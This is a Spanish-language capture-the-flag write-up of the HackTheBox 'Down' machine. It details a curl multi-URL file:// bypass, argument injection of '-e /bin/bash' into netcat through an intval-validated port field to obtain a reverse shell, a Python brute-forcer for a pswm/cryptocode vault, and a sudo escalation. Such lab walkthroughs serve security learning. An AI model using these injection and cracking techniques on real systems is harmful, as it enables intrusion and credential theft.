---
title: Down
platform: HackTheBox
difficulty: Easy
os: Linux
releaseDate: 2025-06-17
date: 2026-04-14
publishedAt: 2026-12-14
tags: [CommandInjection, php, Linux, Easy, HTB]
image: ./thumb.png
imageShape: round
userRank: 1309
rating: 4.6
---

--- 

# Descripcion

La máquina Down de Hack The Box presenta una aplicación web que permite comprobar la disponibilidad de páginas y puertos. Durante la explotación, identificamos una vulnerabilidad de inyección de comandos provocada por una validación incorrecta de parámetros, que nos permite obtener una reverse shell. Una vez dentro del sistema, encontramos un gestor de contraseñas llamado pswm en el directorio personal de otro usuario. Mediante fuerza bruta sobre su cifrado conseguimos recuperar sus credenciales, acceder por SSH y finalmente escalar privilegios hasta obtener acceso como root.

---


# Enumeración

## Nmap

Comenzamos realizando un escaneo de todos los puertos para identificar cuáles se encuentran abiertos.

```bash
nmap -p- --open --min-rate 5000 -n -Pn -sS -v 10.129.234.87
```
![Pasted-image-20261214003006.png](./Images/Pasted-image-20261214003006.png)


Una vez identificados los puertos abiertos, realizamos un segundo escaneo para obtener información más detallada sobre los servicios y ejecutar los scripts predeterminados de Nmap.

```bash
nmap -p22,80 -sC -sV 10.129.234.87
```

## Web

Utilizamos WhatWeb para identificar las tecnologías y componentes empleados por la aplicación web.


```bash
whatweb http://down.htb/
```

![Pasted-image-20261214003011.png](./Images/Pasted-image-20261214003011.png)

- **Web**

![Pasted-image-20261214003016.png](./Images/Pasted-image-20261214003016.png)

> Vemos que estamos ante una página web que permite comprobar si otras páginas están funcionando correctamente. Vamos a probar su funcionamiento introduciendo `google`.

![Pasted-image-20261214003021.png](./Images/Pasted-image-20261214003021.png)

> Si probamos a realizar la petición utilizando la `IP` de la máquina o nuestra propia `IP` (si previamente levantamos un servidor web con `python`), podemos observar su comportamiento.

![Pasted-image-20261214003026.png](./Images/Pasted-image-20261214003026.png)

# Shell como www-data

## Leer archivos

> Vamos a interceptar la petición utilizando `Burp Suite` para analizar cómo se realiza.

![Pasted-image-20261214003031.png](./Images/Pasted-image-20261214003031.png)

> Esta es la petición que se genera. Si nos ponemos en escucha con `nc`, podremos observar las cabeceras que envía la aplicación al realizar la petición.

```bash
nc -nvlp 80
```

![Pasted-image-20261214003036.png](./Images/Pasted-image-20261214003036.png)

> Vemos que está utilizando `curl` para realizar las peticiones. Inicialmente, probamos diferentes operadores de inyección de comandos, como `&&`, `||`, `;` y `\x0a`, pero parece que ninguno funciona.
>
> Vamos a probar a cambiar el protocolo utilizado. En lugar de `http`, intentaremos utilizar `file://`.

![Pasted-image-20261214003041.png](./Images/Pasted-image-20261214003041.png)

> Comprobamos que únicamente permite los protocolos `http` y `https`. Sin embargo, sabemos que `curl` permite realizar peticiones a varias URL si se proporcionan como argumentos. Vamos a comprobar si podemos aprovechar este comportamiento.

![Pasted-image-20261214003047.png](./Images/Pasted-image-20261214003047.png)

![Pasted-image-20261214003051.png](./Images/Pasted-image-20261214003051.png)

> Parece que podemos introducir dos `URL` consecutivas y la aplicación realiza ambas peticiones. Vamos a comprobar si podemos aprovecharlo para introducir una primera URL con el protocolo `http` y una segunda utilizando `file://`, consiguiendo así saltarnos la validación del protocolo.

![Pasted-image-20261214003056.png](./Images/Pasted-image-20261214003056.png)

## Analizando codigo web

> Conseguimos acceder a archivos del sistema a través de la aplicación. Intentamos consultar algunos archivos de `logs` de Apache y SSH, pero no tenemos permisos para acceder a ellos.
>
> Vamos a probar a leer el código fuente del `index.php` de la página web para entender mejor cómo funciona y buscar posibles puntos de entrada.

![Pasted-image-20261214003101.png](./Images/Pasted-image-20261214003101.png)

- **Código fuente de index.php**

```php
<?php
if (isset($_GET['expertmode']) && $_GET['expertmode'] === 'tcp') {
    echo '<h1>Is the port refused, or is it just you?</h1>
        <form id="urlForm" action="index.php?expertmode=tcp" method="POST">
            <input type="text" id="url" name="ip" placeholder="Please enter an IP." required><br>
            <input type="number" id="port" name="port" placeholder="Please enter a port number." required><br>
            <button type="submit">Is it refused?</button>
        </form>';
} else {
    echo '<h1>Is that website down, or is it just you?</h1>
        <form id="urlForm" action="index.php" method="POST">
            <input type="url" id="url" name="url" placeholder="Please enter a URL." required><br>
            <button type="submit">Is it down?</button>
        </form>';
}

if (
    isset($_GET['expertmode']) &&
    $_GET['expertmode'] === 'tcp' &&
    isset($_POST['ip']) &&
    isset($_POST['port'])
) {
    $ip = trim($_POST['ip']);
    $valid_ip = filter_var($ip, FILTER_VALIDATE_IP);

    $port = trim($_POST['port']);
    $port_int = intval($port);
    $valid_port = filter_var($port_int, FILTER_VALIDATE_INT);

    if ($valid_ip && $valid_port) {
        $rc = 255;
        $output = '';

        $ec = escapeshellcmd("/usr/bin/nc -vz $ip $port");
        exec($ec . " 2>&1", $output, $rc);

        echo '<div class="output" id="outputSection">';

        if ($rc === 0) {
            echo "<font size=+1>It is up. It's just you! 😝</font><br><br>";
            echo '<p id="outputDetails"><pre>' . htmlspecialchars(implode("\n", $output)) . '</pre></p>';
        } else {
            echo "<font size=+1>It is down for everyone! 😔</font><br><br>";
            echo '<p id="outputDetails"><pre>' . htmlspecialchars(implode("\n", $output)) . '</pre></p>';
        }
    } else {
        echo '<div class="output" id="outputSection">';
        echo '<font color=red size=+1>Please specify a correct IP and a port between 1 and 65535.</font>';
    }

} elseif (isset($_POST['url'])) {
    $url = trim($_POST['url']);

    if (preg_match('|^https?://|', $url)) {
        $rc = 255;
        $output = '';

        $ec = escapeshellcmd("/usr/bin/curl -s $url");
        exec($ec . " 2>&1", $output, $rc);

        echo '<div class="output" id="outputSection">';

        if ($rc === 0) {
            echo "<font size=+1>It is up. It's just you! 😝</font><br><br>";
            echo '<p id="outputDetails"><pre>' . htmlspecialchars(implode("\n", $output)) . '</pre></p>';
        } else {
            echo "<font size=+1>It is down for everyone! 😔</font><br><br>";
        }
    } else {
        echo '<div class="output" id="outputSection">';
        echo '<font color=red size=+1>Only protocols http or https allowed.</font>';
    }
}
?>

</div>
</div>
<footer>© 2024 isitdownorjustme LLC</footer>
</body>
</html>
```

## Revshell

> Vale, al revisar el código encontramos varios fallos que podrían permitirnos conseguir una `reverse shell`.

1. Si accedemos a `index.php?expertmode=tcp`, podemos enviar los parámetros `ip` y `port` para comprobar si un puerto está abierto en una determinada `IP`.

2. Para realizar esta comprobación, la aplicación utiliza `nc`. Por tanto, si conseguimos inyectar argumentos adicionales, podríamos utilizar `-e /bin/bash` para ejecutar una shell y enviárnosla a nuestra máquina.

3. La aplicación comprueba que la `IP` y el `port` sean válidos, pero hay un detalle importante en la forma en la que valida el puerto:
   ```php
   $port_int = intval($port);
   $valid_port = filter_var($port_int, FILTER_VALIDATE_INT);
   ```
   La función `intval()` únicamente extrae la parte numérica inicial del valor. Por ejemplo, si enviamos `7777 -e /bin/bash`, el resultado de `intval()` será `7777`, por lo que la validación puede considerarse correcta.

4. El problema aparece cuando se construye el comando que posteriormente se ejecuta. En lugar de utilizar el valor validado `$port_int`, se utiliza directamente la variable original `$port`.

5. Esto nos permite introducir argumentos adicionales en el parámetro `port`. Aunque la validación se realiza sobre el valor numérico extraído por `intval()`, el comando de `nc` recibe el contenido original de `$port`, incluyendo los argumentos que hemos añadido:
   ```php
   $ec = escapeshellcmd("/usr/bin/nc -vz $ip $port");
   ```
   De esta forma, podemos aprovechar el comportamiento de `escapeshellcmd()` para introducir argumentos adicionales y conseguir que `nc` ejecute la conexión con `-e /bin/bash`.

- Nos ponemos en escucha con `nc`:

```bash
nc -nvlp 7777
```

- Enviamos la petición añadiendo `-e /bin/bash` al parámetro `port`.

![Pasted-image-20261214003108.png](./Images/Pasted-image-20261214003108.png)

![Pasted-image-20261214003113.png](./Images/Pasted-image-20261214003113.png)

# Shell como aleks

## Enumeracion

> Una vez dentro del sistema, comprobamos los permisos de `sudoers`, los binarios con permisos `SUID` y las `Capabilities`, pero no encontramos nada interesante.

- **Listamos los usuarios del sistema:**

```bash
ls -la /home
cat /etc/passwd | grep "sh"
```

![Pasted-image-20261214003117.png](./Images/Pasted-image-20261214003117.png)

![Pasted-image-20261214003122.png](./Images/Pasted-image-20261214003122.png)

> Vemos que el usuario `aleks` tiene una shell habilitada. Vamos a comprobar qué contiene su directorio personal.

```bash
cd /home/aleks
ls -la
```

![Pasted-image-20261214003128.png](./Images/Pasted-image-20261214003128.png)

> No tenemos acceso al directorio `.ssh`. También comprobamos el contenido de `.bashrc`, pero no encontramos nada interesante. Vamos a investigar qué contiene el directorio `.local`.

![Pasted-image-20261214003133.png](./Images/Pasted-image-20261214003133.png)

> Encontramos un directorio llamado `pswm` que contiene un archivo con el mismo nombre. Al consultar su contenido, vemos que almacena dos cadenas codificadas en `Base64`, separadas por un `*`.

```text
e9laWoKiJ0OdwK05b3hG7xMD+uIBBwl/v01lBRD+pntORa6Z/Xu/TdN3aG/ksAA0Sz55/kLggw==

xHnWpIqBWc25rrHFGPzyTg==*4Nt/05WUbySGyvDgSlpoUw==*u65Jfe0ml9BFaKEviDCHBQ==
```

- **Intentamos decodificarlas:**

![Pasted-image-20261214003145.png](./Images/Pasted-image-20261214003145.png)

## Descifrando Vault

> Obtenemos un resultado que no parece tener sentido. Vamos a investigar por Internet qué es `pswm` y encontramos el siguiente repositorio de GitHub:

```text
https://github.com/Julynx/pswm
```

> Se trata de un programa sencillo escrito en Python que permite almacenar y cifrar contraseñas. Si revisamos su código fuente, encontramos lo siguiente:

![Pasted-image-20261214003150.png](./Images/Pasted-image-20261214003150.png)

> Vemos que utiliza la librería `cryptocode` para realizar el cifrado. Vamos a investigar cómo funciona esta librería y cómo podemos recuperar el contenido original.

> `cryptocode` es una librería de Python que permite cifrar y descifrar texto utilizando una contraseña. Podemos aprovecharlo para crear un pequeño script que pruebe las contraseñas de la `wordlist rockyou` hasta encontrar la que permita descifrar correctamente el contenido.
>
> En el repositorio de GitHub de `cryptocode` encontramos información sobre cómo realizar el descifrado:

```text
https://github.com/gdavid7/cryptocode
```

- **Creamos un script en Python:**

```python
import cryptocode

wordlist = '/usr/share/wordlists/rockyou.txt'

with open(wordlist, 'r') as f:
    for pwd in f:
        pwd = pwd.strip()

        Decrypted = cryptocode.decrypt("e9laWoKiJ0OdwK05b3hG7xMD+uIBBwl/v01lBRD+pntORa6Z/Xu/TdN3aG/ksAA0Sz55/kLggw==*xHnWpIqBWc25rrHFGPzyTg==*4Nt/05WUbySGyvDgSlpoUw==*u65Jfe0ml9BFaKEviDCHBQ==", pwd)

        if Decrypted:
            print(f'Contraseña: {pwd}')
            print(f'Datos: {Decrypted}')
            break
        else:
            pass
```

![Pasted-image-20261214003157.png](./Images/Pasted-image-20261214003157.png)

> Parece que `flower` es la contraseña utilizada para cifrar los datos. Ahora vamos a comprobar si la información descifrada contiene las credenciales del usuario `aleks`. Para ello, probamos a conectarnos mediante SSH.

```text
user: aleks
pass: 1uY3w22uc-Wr{xNHR~+E
```

![Pasted-image-20261214003203.png](./Images/Pasted-image-20261214003203.png)

# Shell como root

## Sudo

> Conseguimos acceder correctamente como el usuario `aleks`. Vamos a comprobar qué privilegios tenemos mediante `sudoers`.

```bash
sudo -l
```

![Pasted-image-20261214003208.png](./Images/Pasted-image-20261214003208.png)

> Vemos que tenemos privilegios de `sudo`. Vamos a aprovecharlos para obtener una shell como `root`.

```bash
sudo -i
```

![Pasted-image-20261214003212.png](./Images/Pasted-image-20261214003212.png)